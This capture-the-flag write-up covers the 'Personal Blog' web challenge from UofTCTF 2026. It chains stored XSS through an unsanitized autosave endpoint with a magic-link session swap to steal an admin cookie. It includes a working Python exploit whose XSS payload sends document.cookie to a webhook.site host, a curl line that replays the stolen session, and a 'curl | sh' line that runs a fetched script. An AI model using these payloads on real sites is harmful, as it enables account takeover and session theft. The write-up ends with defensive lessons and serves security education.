# Personal Blog - UofTCTF 2026 Writeup

**Category:** Web
**Points:** 500
**Solves:** 0 (at time of solve)
**Author:** janky

## The Challenge

We're given a link to a "Personal Blog" application and a cryptic hint: *"For your eyes only?"*

The site lets you register an account, write blog posts with a rich text editor, and report URLs to an admin bot. There's also a `/flag` endpoint that only the admin can access. Classic XSS-to-steal-admin-session setup, right? But there's a twist.

## Initial Recon

Looking at the source code (provided as a zip file), we find a Node.js/Express app with:

- User registration and login
- A blog post editor with autosave
- "Magic links" - tokens that let you log into your account without a password
- A report feature that sends an admin bot to visit URLs
- DOMPurify sanitization on blog content

The flag is at `/flag` but only accessible to admin users:

```javascript
app.get('/flag', requireLogin, (req, res) => {
  if (!req.user.isAdmin) {
    return res.status(403).send('Admins only.');
  }
  return res.send(FLAG);
});
```

So we need to steal the admin's session somehow.

## Finding the Vulnerability

### The XSS Vector

Looking at how blog posts are rendered, I noticed something interesting in `editor.ejs`:

```html
<div id="editor" contenteditable="true"><%- draftContent %></div>
```

That `<%-` in EJS means **unescaped output**. Whatever's in `draftContent` gets rendered as raw HTML. That's our XSS entry point!

But wait - the app uses DOMPurify to sanitize content, right? Let's look closer...

### The Sanitization Bypass

There are two save endpoints:

1. **`/api/save`** - Used when you click "Save"
   ```javascript
   const sanitized = sanitizeHtml(rawContent);  // Server-side DOMPurify
   post.savedContent = sanitized;
   ```

2. **`/api/autosave`** - Used by the auto-save feature every 30 seconds
   ```javascript
   post.draftContent = rawContent;  // NO SANITIZATION!
   ```

The autosave endpoint stores raw content directly! The client-side JavaScript does run DOMPurify before calling autosave, but we can just call the API directly and bypass it entirely.

### The Session Swap Trick

Here's where it gets clever. The app has "magic links" - special URLs that log you into an account. When you visit a magic link, something interesting happens:

```javascript
app.get('/magic/:token', (req, res) => {
  // Save existing session as sid_prev
  const existingSid = req.cookies.sid;
  if (existingSid) {
    res.cookie('sid_prev', existingSid, cookieOptions());
  }

  // Create new session for magic link owner
  const sid = createSession(db, record.userId);
  res.cookie('sid', sid, cookieOptions());

  // Redirect to requested page
  const target = safeRedirect(req.query.redirect);
  return res.redirect(target);
});
```

When someone with an existing session uses a magic link:
1. Their **current session gets saved** as `sid_prev`
2. They get logged into the magic link owner's account
3. They get redirected wherever the `redirect` parameter says

And the cookies are set with `httpOnly: false`, meaning JavaScript can read them!

## The Attack Chain

Putting it all together:

1. **Create an account** and a blog post
2. **Inject XSS payload** by calling `/api/autosave` directly (bypassing client-side sanitization)
3. **Generate a magic link** for our account
4. **Report this URL to the admin bot:**
   ```
   /magic/OUR_TOKEN?redirect=/edit/OUR_POST_ID
   ```

When the admin bot visits:
1. Bot logs into the app as admin (gets `sid` cookie)
2. Bot visits our magic link
3. Magic link saves admin's session as `sid_prev`, logs bot into OUR account
4. Bot gets redirected to our post editor
5. Our XSS payload executes and steals `sid_prev` (the admin's session!)
6. XSS sends the session to our webhook

Then we just use the stolen admin session to hit `/flag`.

## The Exploit

First, I set up everything:

```python
import requests
import re

TARGET = 'http://34.26.148.28:5000'
WEBHOOK = 'https://webhook.site/df338aaf-4f57-4083-b226-2308eeeab082'

session = requests.Session()

# Register and login
session.post(f'{TARGET}/register', data={'username': 'attacker', 'password': 'password123'})
session.post(f'{TARGET}/login', data={'username': 'attacker', 'password': 'password123'})

# Create a post
resp = session.get(f'{TARGET}/edit', allow_redirects=False)
post_id = re.search(r'/edit/(\d+)', resp.headers['Location']).group(1)

# Inject XSS payload directly via autosave API
xss_payload = f'<img src=x onerror="fetch(\'{WEBHOOK}?c=\'+encodeURIComponent(document.cookie))">'
session.post(f'{TARGET}/api/autosave', json={'postId': post_id, 'content': xss_payload})

# Generate magic link
session.post(f'{TARGET}/magic/generate')
resp = session.get(f'{TARGET}/account')
magic_token = re.search(r'/magic/([a-f0-9]{32})', resp.text).group(1)

# This is the URL to report
malicious_url = f'/magic/{magic_token}?redirect=/edit/{post_id}'
```

The server had proof-of-work protection, but they helpfully provide a solver:

```bash
curl -sSfL https://pwn.red/pow | sh -s <challenge>
```

After solving the PoW and submitting the report, I checked my webhook and got:

```
c=sid_prev=91ae9121448dde04c2db77283c8fa95950f8; sid=c7e316b77a5f96c8fc6d34b0e851700874a5
```

The `sid_prev` is the admin's original session! Using it:

```bash
curl -b 'sid=91ae9121448dde04c2db77283c8fa95950f8' http://34.26.148.28:5000/flag
```

## Flag

```
uoftctf{533M5_l1k3_17_W4snt_50_p3r50n41...}
```

(Leetspeak for "SEEMS LIKE IT WASN'T SO PERSONAL..." - nice callback to the challenge name!)

## Key Takeaways

1. **Client-side sanitization isn't enough** - Always sanitize on the server too, especially for stored content
2. **Beware of session juggling** - The `sid_prev` cookie pattern created an unexpected attack surface
3. **httpOnly cookies exist for a reason** - If these cookies were httpOnly, the XSS couldn't have stolen them
4. **Check ALL your endpoints** - The `/api/save` was sanitized, but `/api/autosave` wasn't

Really fun challenge that required chaining multiple subtle vulnerabilities together!
